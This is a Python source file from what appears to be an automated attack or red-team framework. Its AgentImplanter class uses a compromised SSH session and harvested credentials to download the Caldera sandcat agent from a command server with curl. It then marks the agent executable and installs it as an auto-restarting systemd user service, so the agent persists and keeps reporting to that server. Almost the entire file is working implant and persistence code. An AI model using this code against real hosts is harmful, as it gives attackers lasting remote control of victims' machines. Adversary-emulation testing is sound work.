from __future__ import annotations

from typing import Any, Callable
import logging
import time

import paramiko

from state.models import AttackState
from core.constants.facts import FactKey

logger = logging.getLogger(__name__)


class AgentImplanter:
    def __init__(
        self,
        caldera_server: str,
        ssh_session_provider: Callable[[str], paramiko.SSHClient | None],
        *,
        ssh_session_registrar: Callable[[str, paramiko.SSHClient], None] | None = None,
    ) -> None:
        self.caldera_server = caldera_server
        self._ssh_session_provider = ssh_session_provider
        self._ssh_session_registrar = ssh_session_registrar

    def register_ssh_session(self, attack_id: str, ssh_client: paramiko.SSHClient) -> None:
        if self._ssh_session_registrar is not None:
            self._ssh_session_registrar(attack_id, ssh_client)

    def implant_via_ssh(self, state: AttackState, parameters: dict[str, Any]) -> dict[str, Any]:
        agent_type = str(parameters.get("agent_type") or "sandcat").lower()
        if agent_type != "sandcat":
            return {
                "success": False,
                "summary": f"Unsupported agent_type: {agent_type}",
                "agent_present": False,
                "phase": "foothold",
            }
        result = self.deploy_persistent_user_service(state)
        result.setdefault("agent_present", False)
        result.setdefault("phase", "foothold")
        return result

    def deploy_persistent_user_service(self, state: AttackState) -> dict[str, Any]:
        caldera_server = (self.caldera_server or "").strip()
        if not caldera_server or caldera_server in {"localhost", "127.0.0.1"}:
            return {
                "success": False,
                "summary": "Caldera server is not configured with a reachable host.",
                "failure_reason": "caldera_server_unreachable",
            }

        caldera_server = caldera_server.rstrip("/")
        if caldera_server.startswith("http://") or caldera_server.startswith("https://"):
            caldera_base_url = caldera_server
        elif ":" in caldera_server:
            caldera_base_url = f"http://{caldera_server}"
        else:
            caldera_base_url = f"http://{caldera_server}:8888"

        ssh = self._ssh_session_provider(state.attack_id)
        if ssh is None:
            return {
                "success": False,
                "summary": "No active SSH session available for agent deployment.",
                "failure_reason": "no_ssh_session",
            }

        credential = state.facts.get("valid_credential")
        username = None
        if isinstance(credential, dict):
            username = credential.get("username")
        if not username:
            return {
                "success": False,
                "summary": "Missing foothold username for Caldera deployment.",
                "failure_reason": "missing_username",
            }

        foothold_host = state.facts.get(FactKey.FOOTHOLD_HOST) or "unknown"
        stable_paw = f"{username}-{foothold_host}".replace(".", "-")
        
        credential = state.facts.get("valid_credential") or state.facts.get("credential") or {}
        username = credential.get("username") or state.facts.get("used_username")

        sandcat_home = f"/home/{username}"
        sandcat_dir = f"{sandcat_home}/.sandcat"
        sandcat_bin = f"{sandcat_dir}/sandcat"
        service_path = f"{sandcat_home}/.config/systemd/user/sandcat.service"

        if not username:
            return {
            "success": False,
            "summary": "Missing foothold username for Caldera deployment.",
            "failure_reason": "missing_username",
            }
        # sandcat_home = "/home/victim"
        # sandcat_dir = f"{sandcat_home}/.sandcat"
        # sandcat_bin = f"{sandcat_dir}/sandcat"
        # service_path = f"{sandcat_home}/.config/systemd/user/sandcat.service"

        service_unit = (
            "[Unit]\n"
            "Description=User Sandcat Agent\n"
            "After=network-online.target\n\n"
            "[Service]\n"
            "Type=simple\n"
            f"ExecStart={sandcat_bin} -server {caldera_base_url} -group red "
            f"-paw {stable_paw} -v\n"
            "Restart=always\n"
            "RestartSec=10\n"
            f"WorkingDirectory={sandcat_dir}\n\n"
            "[Install]\n"
            "WantedBy=default.target\n"
        )

        precheck_commands = [
            f"echo CALDERA_BASE_URL={caldera_base_url}",
            "whoami",
            "pwd",
            "command -v curl || command -v wget",
            "uname -a",
            f"curl -s -o /dev/null -w \"%{{http_code}}\" {caldera_base_url}",
        ]

        sandcat_temp = f"{sandcat_dir}/sandcat.tmp"

        reuse_service_commands = [
            f"mkdir -p {sandcat_home}/.config/systemd/user",
            f"cat <<'EOF' > {service_path}\n{service_unit}EOF",
            # "systemctl --user daemon-reload",
            # "systemctl --user enable sandcat.service",
            # "systemctl --user restart sandcat.service",
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user daemon-reload",
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user enable sandcat.service",
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user restart sandcat.service",

        ]

        rebuild_commands = [
            f"rm -f {sandcat_bin}",
            f"mkdir -p {sandcat_dir}",
            f"chmod 700 {sandcat_dir}",
            "curl -sS --fail -X POST "
            "-H 'file:sandcat.go' "
            "-H 'platform:linux' "
            f"-H 'server:{caldera_base_url}' "
            "-H 'group:red' "
            f"{caldera_base_url}/file/download -o {sandcat_temp}",
            f"test -s {sandcat_temp}",
            f"chmod +x {sandcat_temp}",
            f"mv {sandcat_temp} {sandcat_bin}",
            f"test -s {sandcat_bin}",
            f"test -x {sandcat_bin}",
        ]

        post_rebuild_service_commands = [
            f"mkdir -p {sandcat_home}/.config/systemd/user",
            f"cat <<'EOF' > {service_path}\n{service_unit}EOF",
            # "systemctl --user daemon-reload",
            # "systemctl --user enable sandcat.service",
            # "systemctl --user restart sandcat.service",
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user daemon-reload",
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user enable sandcat.service",
            "XDG_RUNTIME_DIR=/run/user/$(id -u) systemctl --user restart sandcat.service",
        ]

        diagnostics: list[dict[str, Any]] = []
        errors: list[str] = []
        failure_reason: str | None = None

        def _run_command(command: str) -> dict[str, Any]:
            logger.debug(
                "[CALDERA][DEPLOY] command=%s target=%s username=%s",
                command,
                foothold_host,
                username,
            )
            try:
                _, stdout, stderr = ssh.exec_command(command)
                exit_status = stdout.channel.recv_exit_status() if stdout and stdout.channel else 0
                stdout_text = stdout.read().decode(errors="ignore") if stdout else ""
                stderr_text = stderr.read().decode(errors="ignore") if stderr else ""
                if exit_status != 0:
                    logger.error(
                        "[CALDERA][DEPLOY][FAIL] target=%s username=%s command=\"%s\" exit_code=%s\nstdout=\n%s\nstderr=\n%s\npersistence_path=%s\nsystemd_user_service_path=%s",
                        foothold_host,
                        username,
                        command,
                        exit_status,
                        stdout_text.strip(),
                        stderr_text.strip(),
                        sandcat_dir,
                        service_path,
                    )
                else:
                    logger.debug(
                        "[CALDERA][DEPLOY] exit=%s stdout=%s stderr=%s target=%s username=%s",
                        exit_status,
                        stdout_text.strip(),
                        stderr_text.strip(),
                        foothold_host,
                        username,
                    )
                return {
                    "command": command,
                    "exit_code": exit_status,
                    "stdout": stdout_text,
                    "stderr": stderr_text,
                }
            except Exception as exc:
                logger.error(
                    "[CALDERA][DEPLOY][EXCEPTION] target=%s username=%s command=\"%s\" exception=%s\npersistence_path=%s\nsystemd_user_service_path=%s",
                    foothold_host,
                    username,
                    command,
                    exc,
                    sandcat_dir,
                    service_path,
                )
                return {
                    "command": command,
                    "exit_code": -1,
                    "stdout": "",
                    "stderr": f"exception={exc}",
                }

        for command in precheck_commands:
            result = _run_command(command)
            diagnostics.append(result)
            exit_code = result.get("exit_code")
            stdout_text = (result.get("stdout") or "").strip()
            stderr_text = (result.get("stderr") or "").strip()
            if exit_code != 0:
                errors.append(
                    f"{command} (exit={exit_code}) stdout={stdout_text} stderr={stderr_text}"
                )
                if "command -v curl" in command:
                    failure_reason = failure_reason or "curl_or_wget_missing"
                elif "curl -s -o /dev/null -w" in command:
                    failure_reason = failure_reason or "caldera_unreachable"
                elif "permission denied" in stderr_text.lower():
                    failure_reason = failure_reason or "permission_denied"
                else:
                    failure_reason = failure_reason or "ssh_execution_failed"
            elif "curl -s -o /dev/null -w" in command:
                if stdout_text and stdout_text != "200":
                    errors.append(
                        f"caldera_connectivity http_code={stdout_text}"
                    )
                    failure_reason = failure_reason or "caldera_unreachable"

        if failure_reason:
            return {
                "success": False,
                "summary": "Pre-check failed before Caldera deployment.",
                "failure_reason": failure_reason,
                "errors": errors,
                "diagnostics": diagnostics,
                "target_host": foothold_host,
                "username": username,
            }

        directory_check = _run_command(f"test -d {sandcat_bin}")
        diagnostics.append(directory_check)
        if directory_check.get("exit_code") == 0:
            return {
                "success": False,
                "summary": "Sandcat path is a directory; refusing to replace it.",
                "failure_reason": "sandcat_path_is_directory",
                "diagnostics": diagnostics,
                "target_host": foothold_host,
                "username": username,
            }

        validity_checks = [
            f"test -f {sandcat_bin}",
            f"test -s {sandcat_bin}",
            f"test -x {sandcat_bin}",
        ]
        sandcat_valid = True
        for command in validity_checks:
            result = _run_command(command)
            diagnostics.append(result)
            if result.get("exit_code") != 0:
                sandcat_valid = False
                break

        if sandcat_valid:
            for command in reuse_service_commands:
                result = _run_command(command)
                diagnostics.append(result)
                exit_code = result.get("exit_code")
                stdout_text = (result.get("stdout") or "").strip()
                stderr_text = (result.get("stderr") or "").strip()
                if exit_code != 0:
                    errors.append(
                        f"{command} (exit={exit_code}) stdout={stdout_text} stderr={stderr_text}"
                    )
                    failure_reason = "persistence_installation_failed"
                    return {
                        "success": False,
                        "summary": "Persistent sandcat service setup failed.",
                        "failure_reason": failure_reason,
                        "errors": errors,
                        "diagnostics": diagnostics,
                        "target_host": foothold_host,
                        "username": username,
                    }
            return {
                "success": True,
                "summary": "Persistent sandcat service started using existing binary.",
                "stable_paw": stable_paw,
                "service_path": service_path,
                "diagnostics": diagnostics,
                "target_host": foothold_host,
                "username": username,
            }

        for command in rebuild_commands:
            result = _run_command(command)
            diagnostics.append(result)
            exit_code = result.get("exit_code")
            stdout_text = (result.get("stdout") or "").strip()
            stderr_text = (result.get("stderr") or "").strip()
            if exit_code != 0:
                errors.append(
                    f"{command} (exit={exit_code}) stdout={stdout_text} stderr={stderr_text}"
                )
                if "file/download" in command:
                    failure_reason = "sandcat_download_failed"
                elif command.startswith("test -s "):
                    failure_reason = "sandcat_file_empty"
                elif command.startswith("chmod "):
                    failure_reason = "chmod_failed"
                elif command.startswith("mv "):
                    failure_reason = "sandcat_move_failed"
                else:
                    failure_reason = "sandcat_download_failed"
                return {
                    "success": False,
                    "summary": "Sandcat rebuild or verification failed.",
                    "failure_reason": failure_reason,
                    "errors": errors,
                    "diagnostics": diagnostics,
                    "target_host": foothold_host,
                    "username": username,
                }

        for command in post_rebuild_service_commands:
            result = _run_command(command)
            diagnostics.append(result)
            exit_code = result.get("exit_code")
            stdout_text = (result.get("stdout") or "").strip()
            stderr_text = (result.get("stderr") or "").strip()
            if exit_code != 0:
                errors.append(
                    f"{command} (exit={exit_code}) stdout={stdout_text} stderr={stderr_text}"
                )
                failure_reason = "persistence_installation_failed"
                return {
                    "success": False,
                    "summary": "Persistent sandcat deployment failed.",
                    "failure_reason": failure_reason,
                    "errors": errors,
                    "diagnostics": diagnostics,
                    "target_host": foothold_host,
                    "username": username,
                }

        return {
            "success": True,
            "summary": "Persistent sandcat service installed and started.",
            "stable_paw": stable_paw,
            "service_path": service_path,
            "diagnostics": diagnostics,
            "target_host": foothold_host,
            "username": username,
        }

    def execute_command_via_ssh(self, state: AttackState, command: str) -> dict[str, Any]:
        ssh = self._ssh_session_provider(state.attack_id)
        if ssh is None:
            return {
                "success": False,
                "summary": "No active SSH session available for command execution.",
            }

        try:
            logger.debug("[CALDERA][DEPLOY] starting ssh deploy")
            logger.debug("[CALDERA][DEPLOY] command=%s", command)
            ssh.exec_command(command)
            logger.debug("[CALDERA][DEPLOY] sandcat command sent")
            time.sleep(2)
            success = True
            summary = "Remote command sent successfully."
            result = {
                "success": success,
                "summary": summary,
            }
            return result
        except Exception as exc:
            return {
                "success": False,
                "summary": f"Remote command execution error: {exc}",
            }
